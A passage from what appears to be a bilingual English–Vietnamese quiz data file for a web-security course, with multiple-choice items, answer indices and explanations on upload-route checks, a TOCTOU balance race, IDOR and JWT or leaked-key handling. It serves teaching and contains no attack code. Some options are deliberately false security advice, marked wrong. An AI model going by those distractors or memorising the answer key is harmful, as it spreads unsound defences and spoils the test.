              "Sibling upload routes (like presigned-URL endpoints) that sign raw client ContentType without calling assertSafeUploadType(), or complete/cleanup cron paths that accept client object keys without checking ownership.|||Các nhánh upload anh em (như tuyến cấp URL ký sẵn) ký thẳng ContentType từ client mà bỏ qua assertSafeUploadType(), hoặc luồng complete/cron nhận object key từ client mà không kiểm chủ sở hữu.",
              "A multer filename parser issue that silently rejects valid PNG uploads whenever the user's file extension is uppercase (.PNG) instead of lowercase (.png), breaking image uploads on mobile devices.|||Một lỗi phân tích tên tệp của multer âm thầm từ chối ảnh PNG hợp lệ mỗi khi phần mở rộng tệp viết hoa (.PNG) thay vì chữ thường (.png), làm hỏng luồng tải ảnh trên thiết bị di động.",
              "Missing helmet() Content-Security-Policy headers on the upload route, which causes modern browsers to block multipart/form-data requests and silently drop the uploaded file before it reaches Express.|||Thiếu header Content-Security-Policy của helmet() trên tuyến upload, khiến trình duyệt hiện đại chặn yêu cầu multipart/form-data và âm thầm làm rơi tệp trước khi tới được Express.",
              "An Express body-parser memory leak caused by buffering uploaded files in RAM instead of streaming them, which only affects endpoints using multer and has nothing to do with sibling presigned-URL routes.|||Một lỗi rò rỉ bộ nhớ của body-parser do gom tệp tải lên trong RAM thay vì dùng stream, chỉ ảnh hưởng các tuyến dùng multer và không liên quan tới các tuyến cấp URL ký sẵn khác."
            ],
            "correctIndex": 0,
            "points": 1,
            "explanation": "A is correct (Lesson 10.3 & real student project incident): comments decay as code grows and never substitute for tracing every caller of a sensitive sink. Backward tracing from R2/S3 presign and delete calls exposes sibling upload paths that skip the shared content-type guard as well as second-order flows (like complete + cleanup cron) where client-controlled keys can target another user's objects. B, C, and D describe unrelated parser/header/memory claims that miss the core broken trust boundaries across sibling callers.|||A đúng (Bài 10.3 & phát hiện thật trên dự án sinh viên): dòng comment nhanh chóng lỗi thời khi mã nguồn phình to và không bao giờ thay được việc truy vết mọi nơi gọi tới đích nhạy cảm. Truy vết ngược từ chỗ ký URL R2/S3 và chỗ xoá object sẽ bắt trúng các tuyến upload anh em đi vòng qua chốt kiểm kiểu tệp dùng chung, cùng lỗi dữ liệu bậc hai (như tuyến complete và cron dọn dẹp nhận key do client gửi mà không đối chiếu chủ sở hữu). B, C và D là các suy đoán lạc hướng về phần mở rộng, header hay RAM, không chạm tới ranh giới tin cậy bị thủng giữa các nhánh anh em."
          },
          {
            "question": "You review an Express checkout route where all SQL queries already use parameterised placeholders (?) and req.user.id comes from a verified token. The handler runs: (1) SELECT balance FROM users WHERE id = ?; (2) if (balance < price) return 400; (3) await someAsyncStep(); (4) UPDATE users SET balance = balance - ? WHERE id = ?. A user with 100,000 VND sends two 100,000 VND purchase requests simultaneously. What happens, and what is the proper fix?|||Bạn rà soát một tuyến thanh toán Express đã dùng SQL tham số hoá (?) đầy đủ và lấy req.user.id từ token hợp lệ. Mã xử lý chạy theo thứ tự: (1) SELECT balance FROM users WHERE id = ?; (2) if (balance < price) return 400; (3) await someAsyncStep(); (4) UPDATE users SET balance = balance - ? WHERE id = ?. Một người dùng có 100.000đ gửi 2 yêu cầu mua 100.000đ cùng lúc. Chuyện gì xảy ra và cách vá tận gốc là gì?",
            "options": [
              "Parameterised SQL queries automatically acquire an exclusive lock on the user row across separate HTTP requests, so the second request always fails with 400 and no backend fix is required.|||Truy vấn SQL tham số hoá tự động lấy khoá độc quyền trên dòng người dùng xuyên qua các yêu cầu HTTP tách rời, nên yêu cầu thứ hai luôn trả 400 và không cần sửa gì ở backend.",
              "Disabling the \"Pay\" button in the React frontend immediately after the first click and adding a 500ms debounce is enough to stop two simultaneous requests from ever reaching Express.|||Chỉ cần làm mờ (disable) nút \"Thanh toán\" trên giao diện React ngay sau cú bấm đầu tiên kèm trễ 500ms là đủ ngăn hai yêu cầu song song gửi tới máy chủ Express.",
              "Both pass step (2) seeing 100,000 and both deduct, leaving -100,000 (TOCTOU race condition); fix with one atomic UPDATE (\"... WHERE id = ? AND balance >= ?\") and check changes === 1.|||Cả hai cùng qua bước (2) thấy 100.000 rồi cùng trừ, làm ví âm -100.000 (lỗi tranh chấp TOCTOU); cần vá bằng MỘT câu UPDATE nguyên tử (\"... WHERE id = ? AND balance >= ?\") và kiểm số dòng đổi === 1.",
              "Switching the endpoint method from POST to PUT makes Express automatically detect duplicate concurrent calls for the same req.user.id and reject the second one with HTTP 409 Conflict.|||Đổi phương thức của tuyến từ POST sang PUT sẽ khiến Express tự động phát hiện hai yêu cầu song song từ cùng req.user.id và từ chối yêu cầu thứ hai bằng mã 409 Conflict."
            ],
            "correctIndex": 2,
            "points": 1,
            "explanation": "C is correct (Lesson 10.3): checking balance in one query and subtracting in a later query creates a Time-of-Check to Time-of-Use (TOCTOU) window — two concurrent requests both see 100,000 and both succeed, leaving -100,000. Combining the check and update into one atomic conditional SQL statement (UPDATE users SET balance = balance - ? WHERE id = ? AND balance >= ?) and verifying affected rows === 1 (while always deriving price from the DB, never from the client) closes the race condition cleanly. B is the most tempting client-trust trap: an attacker never needs your React button — they can send parallel requests directly via curl or Promise.all.|||C đúng (Bài 10.3): đọc kiểm tra số dư ở một câu truy vấn rồi trừ tiền ở câu sau tạo ra khe hở giữa lúc kiểm và lúc dùng (TOCTOU — điều kiện tranh chấp); hai yêu cầu song song đều thấy 100.000 và cùng trừ thành công, làm ví âm -100.000. Gộp điều kiện kiểm và phép trừ vào MỘT câu SQL nguyên tử (UPDATE users SET balance = balance - ? WHERE id = ? AND balance >= ?) rồi kiểm tra số dòng cập nhật === 1 (đồng thời luôn lấy giá từ CSDL, không tin giá client gửi) mới khoá chặt được lỗi. B là bẫy tin client kinh điển: kẻ tấn công không hề bấm nút React — họ bắn song song trực tiếp bằng curl hoặc Promise.all."
          },
          {
            "question": "In an OJT backend interview, the interviewer shows you \"GET /api/invoices/:id\" which returns any invoice matching :id without verifying \"invoice.owner_id === req.user.id\", and asks you to classify and fix it. Which answer scores full marks without falling into a classic half-fix trap?|||Trong buổi phỏng vấn backend OJT, người phỏng vấn đưa đoạn mã \"GET /api/invoices/:id\" trả về bất kỳ hoá đơn nào khớp :id mà không kiểm \"invoice.owner_id === req.user.id\", rồi hỏi bạn phân loại và cách vá. Câu trả lời nào ghi điểm trọn vẹn mà không dính bẫy \"vá nửa vời\"?",
            "options": [
              "\"This is A10:2025 SSRF; replacing integer IDs with random UUIDs and tightening our CORS Access-Control-Allow-Origin header completely stops attackers from calling the endpoint with curl.\"|||\"Đây là lỗ hổng A10:2025 SSRF; đổi ID số nguyên sang UUID ngẫu nhiên và siết header CORS Access-Control-Allow-Origin sẽ chặn hoàn toàn kẻ tấn công gọi tuyến API bằng curl.\"",
              "\"This is IDOR/BOLA under A01:2025 Broken Access Control (which also includes SSRF). Neither UUIDs nor CORS stop curl; enforce WHERE id = ? AND owner_id = ? on the server and add a regression test.\"|||\"Đây là IDOR/BOLA thuộc A01:2025 Phân quyền hỏng (bản 2025 đã gộp cả SSRF). UUID và CORS đều không chặn được curl; phải ép WHERE id = ? AND owner_id = ? ở server và viết test hồi quy.\"",
              "\"This is A05:2025 Injection; hiding other users' invoice links in the React sidebar and validating :id with a strict positive-integer regex prevents unauthorised users from reading the invoice.\"|||\"Đây là A05:2025 Injection; ẩn liên kết hoá đơn người khác trên thanh bên React và kiểm :id bằng regex số nguyên dương nghiêm ngặt là đủ ngăn người không có quyền đọc hoá đơn.\"",
              "\"This is A07:2025 Authentication Failure; hashing :id with SHA-256 on the frontend before sending it in the URL guarantees that only the rightful account owner can query that invoice.\"|||\"Đây là A07:2025 Lỗi xác thực; băm :id bằng SHA-256 ở phía frontend trước khi gửi lên URL sẽ đảm bảo chỉ chủ tài khoản hợp lệ mới truy vấn được đúng hoá đơn đó.\""
            ],
            "correctIndex": 1,
            "points": 1,
            "explanation": "B is correct (Lesson 10.4): it uses the R-E-F-T structure cleanly — names the exact root cause (IDOR/BOLA under A01:2025 Broken Access Control, accurately noting OWASP Top 10:2025 where SSRF merged into A01:2025), debunks the two favourite interview follow-up traps (UUID is obfuscation, not authorisation; CORS is browser-enforced and bypassed by curl/Postman), and gives the server-side ownership query using req.user.id plus an automated regression test. A is the most dangerous trap: it misclassifies OWASP 2025 and confidently repeats two wrong defences that interviewers immediately fail candidates on.|||B đúng (Bài 10.4): trả lời chuẩn theo khung R-E-F-T — chỉ đúng nguyên nhân gốc (IDOR/BOLA thuộc A01:2025 Phân quyền hỏng, nắm chuẩn OWASP Top 10:2025 nơi SSRF đã gộp vào A01:2025), bẻ gọn hai cái bẫy phỏng vấn hay xoáy nhất (UUID chỉ làm khó đoán chứ không thay kiểm quyền; CORS chỉ trình duyệt thi hành, không chặn được curl/Postman), rồi chốt cách vá ở câu truy vấn server theo req.user.id kèm test hồi quy tự động. A là bẫy nguy hiểm nhất: gọi sai mục OWASP 2025 và tự tin nêu hai biện pháp vá nhầm khiến phỏng vấn viên đánh trượt ngay."
          },
          {
            "question": "An interviewer asks two rapid-fire questions: (1) \"After a user suspects their JWT was stolen and changes their password, if the frontend removes the JWT from localStorage, is the attacker immediately kicked out?\" and (2) \"A teammate accidentally pushed .env with a live API key to a public GitHub repo — is running git revert enough?\" What is the accurate answer to both?|||Phỏng vấn viên hỏi dồn hai câu: (1) \"Người dùng nghi bị lộ JWT nên đổi mật khẩu; nếu frontend xoá JWT khỏi localStorage thì kẻ xấu đã bị đá ra ngay chưa?\" và (2) \"Đồng đội lỡ push tệp .env chứa API key thật lên kho GitHub công khai — chạy git revert có đủ không?\" Câu trả lời chính xác cho cả hai là gì?",
            "options": [
              "(1) Yes, clearing localStorage automatically invalidates the JWT signature on the server so stolen copies fail; (2) Yes, git revert erases the secret from GitHub history so key rotation is optional.|||(1) Có, xoá localStorage tự động làm hỏng chữ ký JWT trên máy chủ nên bản sao bị cắp sẽ lỗi; (2) Có, git revert xoá sạch bí mật khỏi lịch sử GitHub nên không nhất thiết phải xoay khoá.",
              "(1) No, moving the JWT from localStorage into sessionStorage forces the attacker's copied token to expire immediately; (2) Yes, switching the repo to Private right after git revert stops anyone from using the key.|||(1) Chưa, chuyển JWT từ localStorage sang sessionStorage sẽ ép bản sao token của kẻ xấu hết hạn ngay; (2) Đủ, đổi kho sang Private ngay sau khi git revert là không ai dùng được khoá nữa.",
              "(1) Yes, as long as the backend signs JWTs with HS256 instead of alg: none so old tokens reject automatically; (2) No, you just need to run git commit --amend and force-push without rotating the exposed key.|||(1) Có, miễn backend ký JWT bằng HS256 thay vì alg: none để token cũ tự bị từ chối; (2) Không, chỉ cần chạy git commit --amend rồi force-push đè lên là xong mà không cần xoay khoá lộ.",
              "(1) No — enforce server-side revocation (bump roleVersion in DB and verify it in every REST auth middleware & /auth/refresh); (2) No — revoke and rotate every exposed key FIRST, then clean Git history.|||(1) Chưa — phải thu hồi phía server (tăng roleVersion trong CSDL và đối chiếu ở mọi middleware REST lẫn /auth/refresh); (2) Không — thu hồi và xoay mọi khoá lộ NGAY ĐẦU TIÊN, rồi mới dọn lịch sử Git."
            ],
            "correctIndex": 3,
            "points": 1,
            "explanation": "D is correct (Lesson 10.4 & real student project incident): deleting localStorage only cleans the user's own browser, doing nothing to a stolen copy — and simply incrementing roleVersion in the DB is useless unless every REST middleware AND /auth/refresh actually check it on each request (returning 401 SESSION_REVOKED, alongside storing tokens in HttpOnly cookies). For a leaked .env, git revert creates a new commit while leaving the secret in the old commit, and automated bots scrape public GitHub pushes in seconds — revoking and rotating exposed keys is always step #1, followed by cleaning Git history and enabling secret scanning. A and C are classic traps because neither client-side deletion nor rewriting Git commits can revoke credentials that an attacker already copied.|||D đúng (Bài 10.4 & sự cố thật trên dự án sinh viên): xoá localStorage chỉ dọn trên trình duyệt của nạn nhân, chẳng đụng tới bản sao JWT kẻ xấu đang cầm — và chỉ tăng roleVersion trong CSDL cũng vô dụng nếu mọi middleware REST lẫn /auth/refresh không đọc và đối chiếu nó trên từng yêu cầu (trả 401 SESSION_REVOKED, kết hợp lưu phiên trong cookie HttpOnly). Với tệp .env lỡ push công khai, git revert chỉ tạo commit mới còn commit cũ vẫn chứa nguyên bí mật, và bot quét GitHub công khai cực nhanh — nên thu hồi và xoay toàn bộ khoá bị lộ luôn là bước số 1, rồi mới dọn lịch sử Git và gắn quét bí mật. A và C là các bẫy kinh điển vì xoá phía client hay sửa lịch sử Git đều không thể vô hiệu hoá thông tin xác thực kẻ xấu đã chép xong."
          }
        ]
      },
    },
  ],
};
